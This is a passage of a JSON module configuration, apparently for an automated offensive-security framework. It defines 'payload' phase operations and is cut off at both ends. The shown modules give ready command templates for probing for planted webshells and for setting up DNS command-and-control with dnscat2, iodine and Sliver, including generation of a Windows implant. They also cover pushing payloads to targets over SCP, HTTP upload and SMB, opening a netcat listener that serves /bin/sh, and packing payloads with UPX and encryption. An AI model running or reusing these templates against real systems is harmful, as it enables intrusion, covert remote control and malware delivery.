              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            }
          ],
          "runner": "script",
          "binary": "nuclei",
          "args": [
            "-u",
            "{url}",
            "-tags",
            "webshell,backdoor",
            "-silent",
            "-nc"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Shell Path Probe",
          "label": "Shell Path Probe",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_webshell_deployment_shell_path_probe_httpx_pd.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            }
          ],
          "runner": "script",
          "binary": "httpx-pd",
          "args": [
            "-u",
            "{url}/uploads/shell.php",
            "-sc",
            "-silent",
            "-nc"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Upload Surface Crawl",
          "label": "Upload Surface Crawl",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_webshell_deployment_upload_surface_crawl_katana.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            }
          ],
          "runner": "script",
          "binary": "katana",
          "args": [
            "-u",
            "{url}",
            "-d",
            "2",
            "-silent"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Shell Artifact Verify",
          "label": "Shell Artifact Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_webshell_deployment_shell_artifact_verify_file.txt",
          "inputs": [
            {
              "key": "url",
              "type": "text",
              "required": false,
              "default": "",
              "help": "url"
            },
            {
              "key": "path",
              "type": "text",
              "required": false,
              "default": "",
              "help": "path"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{path}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "payload.dns-c2",
      "phase": "payload",
      "label": "DNS C2",
      "summary": "Establish DNS-based command and control channels",
      "risk": "R1",
      "noise": "silent",
      "mitre": [
        "T1588.001",
        "T1587.001"
      ],
      "platforms": [
        "linux",
        "android",
        "windows"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "artifact:payload"
      ],
      "inputs": [
        {
          "key": "domain",
          "type": "domain",
          "required": true
        },
        {
          "key": "lhost",
          "type": "target",
          "required": true
        }
      ],
      "operations": [
        {
          "name": "DNS Server Start",
          "label": "DNS Server Start",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_dns_c2_dns_server_start_dnscat2.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            }
          ],
          "runner": "script",
          "binary": "dnscat2",
          "args": [
            "{domain}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "IP over DNS Server",
          "label": "IP over DNS Server",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_dns_c2_ip_over_dns_server_iodined.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            }
          ],
          "runner": "script",
          "binary": "iodined",
          "args": [
            "-f",
            "-P",
            "tsec",
            "10.0.0.1",
            "t.{domain}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "NS Delegation Check",
          "label": "NS Delegation Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_dns_c2_ns_delegation_check_dig.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            }
          ],
          "runner": "script",
          "binary": "dig",
          "args": [
            "+short",
            "t.{domain}",
            "NS"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "TXT Beacon Probe",
          "label": "TXT Beacon Probe",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_dns_c2_txt_beacon_probe_dig.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            }
          ],
          "runner": "script",
          "binary": "dig",
          "args": [
            "@{lhost}",
            "beacon.t.{domain}",
            "TXT"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "CNAME Beacon Probe",
          "label": "CNAME Beacon Probe",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_dns_c2_cname_beacon_probe_dig.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            }
          ],
          "runner": "script",
          "binary": "dig",
          "args": [
            "@{lhost}",
            "beacon.t.{domain}",
            "CNAME"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "DNS Implant Build",
          "label": "DNS Implant Build",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_dns_c2_dns_implant_build_sliver.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            }
          ],
          "runner": "script",
          "binary": "sliver",
          "args": [
            "generate",
            "--dns",
            "{lhost}",
            "--os",
            "windows",
            "--format",
            "exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "DNS Listener Start",
          "label": "DNS Listener Start",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_dns_c2_dns_listener_start_sliver.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            }
          ],
          "runner": "script",
          "binary": "sliver",
          "args": [
            "dns",
            "--lport",
            "53",
            "--domains",
            "t.{domain}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Session Check",
          "label": "Session Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_dns_c2_session_check_sliver.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            }
          ],
          "runner": "script",
          "binary": "sliver",
          "args": [
            "sessions"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "DNS Beacon Sniff",
          "label": "DNS Beacon Sniff",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_dns_c2_dns_beacon_sniff_tcpdump.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            }
          ],
          "runner": "script",
          "binary": "tcpdump",
          "args": [
            "-i",
            "eth0",
            "-c",
            "20",
            "-nn",
            "port",
            "53"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "DNS C2 Filter",
          "label": "DNS C2 Filter",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_dns_c2_dns_c2_filter_tshark.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            }
          ],
          "runner": "script",
          "binary": "tshark",
          "args": [
            "-i",
            "eth0",
            "-Y",
            "dns.qry.name contains \"t.{domain}\"",
            "-a",
            "duration:30"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Port 53 Verify",
          "label": "Port 53 Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_dns_c2_port_53_verify_ss.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            }
          ],
          "runner": "script",
          "binary": "ss",
          "args": [
            "-ulnp"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Resolver Check",
          "label": "Resolver Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_dns_c2_resolver_check_nslookup.txt",
          "inputs": [
            {
              "key": "domain",
              "type": "text",
              "required": false,
              "default": "",
              "help": "domain"
            },
            {
              "key": "lhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lhost"
            }
          ],
          "runner": "script",
          "binary": "nslookup",
          "args": [
            "beacon.t.{domain}",
            "{lhost}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    },
    {
      "id": "payload.payload-delivery",
      "phase": "payload",
      "label": "PAYLOAD DELIVERY",
      "summary": "Transfer built payloads to target-reachable drop points",
      "risk": "R1",
      "noise": "silent",
      "mitre": [
        "T1588.001",
        "T1587.001"
      ],
      "platforms": [
        "linux",
        "android",
        "windows"
      ],
      "privileges": [
        "none"
      ],
      "network": true,
      "parser": "lines",
      "timeout": 600,
      "opsec_safe": true,
      "schema": 3,
      "requires_artifacts": [],
      "provides": [
        "artifact:payload"
      ],
      "inputs": [
        {
          "key": "rhost",
          "type": "target",
          "required": true
        },
        {
          "key": "rport",
          "type": "port",
          "required": false,
          "default": "8000"
        },
        {
          "key": "lport",
          "type": "port",
          "required": false,
          "default": "4444"
        },
        {
          "key": "payload",
          "type": "file",
          "required": true
        },
        {
          "key": "user",
          "type": "username",
          "required": false
        }
      ],
      "operations": [
        {
          "name": "SSH Payload Push",
          "label": "SSH Payload Push",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_delivery_ssh_payload_push_scp.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "rport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rport"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "user"
            }
          ],
          "runner": "script",
          "binary": "scp",
          "args": [
            "-o",
            "StrictHostKeyChecking=no",
            "{payload}",
            "{user}@{rhost}:/tmp/"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Web Drop Upload",
          "label": "Web Drop Upload",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_delivery_web_drop_upload_curl.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "rport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rport"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "user"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "-F",
            "file=@{payload}",
            "http://{rhost}:{rport}/upload"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Web Drop Verify",
          "label": "Web Drop Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_delivery_web_drop_verify_curl.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "rport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rport"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "user"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-skI",
            "http://{rhost}:{rport}/payload.exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Web Drop Pullback Check",
          "label": "Web Drop Pullback Check",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_delivery_web_drop_pullback_check_curl.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "rport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rport"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "user"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "-o",
            "/dev/null",
            "-w",
            "%{http_code} %{size_download}",
            "http://{rhost}:{rport}/payload.exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "SMB Share Host",
          "label": "SMB Share Host",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_delivery_smb_share_host_smbserver_py.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "rport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rport"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "user"
            }
          ],
          "runner": "script",
          "binary": "smbserver.py",
          "args": [
            "tsecshare",
            ".",
            "-smb2support"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "SMB Payload Push",
          "label": "SMB Payload Push",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_delivery_smb_payload_push_smbclient.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "rport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rport"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "user"
            }
          ],
          "runner": "script",
          "binary": "smbclient",
          "args": [
            "//{rhost}/tsecshare",
            "-c",
            "put {payload} payload.exe",
            "-N"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Direct Port Push",
          "label": "Direct Port Push",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_delivery_direct_port_push_nc.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "rport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rport"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "user"
            }
          ],
          "runner": "script",
          "binary": "nc",
          "args": [
            "-w",
            "10",
            "-n",
            "-l",
            "{lport}",
            "-k",
            "-e",
            "/bin/sh"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Pre Transfer Hash",
          "label": "Pre Transfer Hash",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_delivery_pre_transfer_hash_sha256sum.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "rport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rport"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "user"
            }
          ],
          "runner": "script",
          "binary": "sha256sum",
          "args": [
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Delivery Size Minimise",
          "label": "Delivery Size Minimise",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_delivery_delivery_size_minimise_upx.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "rport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rport"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "user"
            }
          ],
          "runner": "script",
          "binary": "upx",
          "args": [
            "--best",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Encrypted Delivery Pack",
          "label": "Encrypted Delivery Pack",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_delivery_encrypted_delivery_pack_7z.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "rport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rport"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "user"
            }
          ],
          "runner": "script",
          "binary": "7z",
          "args": [
            "a",
            "-p",
            "{artifacts}/delivery.7z",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "GPG Delivery Encrypt",
          "label": "GPG Delivery Encrypt",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_delivery_gpg_delivery_encrypt_gpg.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "rport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rport"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "user"
            }
          ],
          "runner": "script",
          "binary": "gpg",
          "args": [
            "--batch",
            "--yes",
            "--symmetric",
            "--passphrase",
            "tsec",
            "--output",
            "{artifacts}/delivery.gpg",
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Delivery Artifact Verify",
          "label": "Delivery Artifact Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_delivery_delivery_artifact_verify_file.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "rport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rport"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "user"
            }
          ],
          "runner": "script",
          "binary": "file",
          "args": [
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Attachment Metadata Sweep",
          "label": "Attachment Metadata Sweep",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_delivery_attachment_metadata_sweep_exiftool.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "rport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rport"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "user"
            }
          ],
          "runner": "script",
          "binary": "exiftool",
          "args": [
            "{payload}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Multipart Range Probe",
          "label": "Multipart Range Probe",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_delivery_multipart_range_probe_curl.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "rport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rport"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "user"
            }
          ],
          "runner": "script",
          "binary": "curl",
          "args": [
            "--max-time",
            "30",
            "-sk",
            "-r",
            "0-99",
            "-o",
            "/dev/null",
            "-w",
            "%{http_code}",
            "http://{rhost}:{rport}/payload.exe"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Drop Port Reachability",
          "label": "Drop Port Reachability",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_delivery_drop_port_reachability_nmap.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "rport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rport"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "user"
            }
          ],
          "runner": "script",
          "binary": "nmap",
          "args": [
            "-Pn",
            "-sT",
            "-p",
            "{rport}",
            "{rhost}"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        },
        {
          "name": "Push Socket Verify",
          "label": "Push Socket Verify",
          "timeout": 600,
          "parser": "lines",
          "out_file": "payload_payload_delivery_push_socket_verify_ss.txt",
          "inputs": [
            {
              "key": "rhost",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rhost"
            },
            {
              "key": "rport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "rport"
            },
            {
              "key": "lport",
              "type": "text",
              "required": false,
              "default": "",
              "help": "lport"
            },
            {
              "key": "payload",
              "type": "text",
              "required": false,
              "default": "",
              "help": "payload"
            },
            {
              "key": "user",
              "type": "text",
              "required": false,
              "default": "",
              "help": "user"
            }
          ],
          "runner": "script",
          "binary": "ss",
          "args": [
            "-tnp"
          ],
          "output": "lines",
          "network": true,
          "post": [],
          "post_inputs": [],
          "success_regex": "",
          "failure_regex": "",
          "timeout_class": "normal",
          "noise": "silent",
          "opsec_safe": true,
          "idempotent": true
        }
      ]
    }
  ],
  "providers": [
    {
      "name": "msfvenom",
      "binary": "msfvenom"
    },
    {
      "name": "msfconsole",
      "binary": "msfconsole"
    },
    {
      "name": "base64",
      "binary": "base64"
    },
    {
      "name": "xxd",
      "binary": "xxd"
    },
    {
      "name": "openssl",
      "binary": "openssl"
    },
    {
      "name": "gzip",
      "binary": "gzip"
    },
    {
      "name": "upx",
      "binary": "upx"
    },
    {
      "name": "pwgen",
      "binary": "pwgen"
    },
    {
      "name": "donut",
      "binary": "donut"
    },
    {
      "name": "file",
      "binary": "file"
    },
    {
      "name": "sha256sum",
      "binary": "sha256sum"
    },
    {
      "name": "strings",
      "binary": "strings"
    },
    {
      "name": "objdump",
      "binary": "objdump"
    },
    {
      "name": "readelf",
      "binary": "readelf"
    },
    {
      "name": "objcopy",
      "binary": "objcopy"
    },
    {
      "name": "ls",
      "binary": "ls"
    },
    {
      "name": "echo",
      "binary": "echo"
    },
    {
      "name": "python3",
      "binary": "python3"
    },
    {
      "name": "exiftool",
      "binary": "exiftool"
    },
    {
      "name": "sliver",
      "binary": "sliver"
    },
    {
      "name": "go",
      "binary": "go"
    },
    {
      "name": "garble",
      "binary": "garble"
    },
    {
      "name": "curl",
      "binary": "curl"
    },
    {
      "name": "pyinstaller",
      "binary": "pyinstaller"
    },
    {
      "name": "shc",
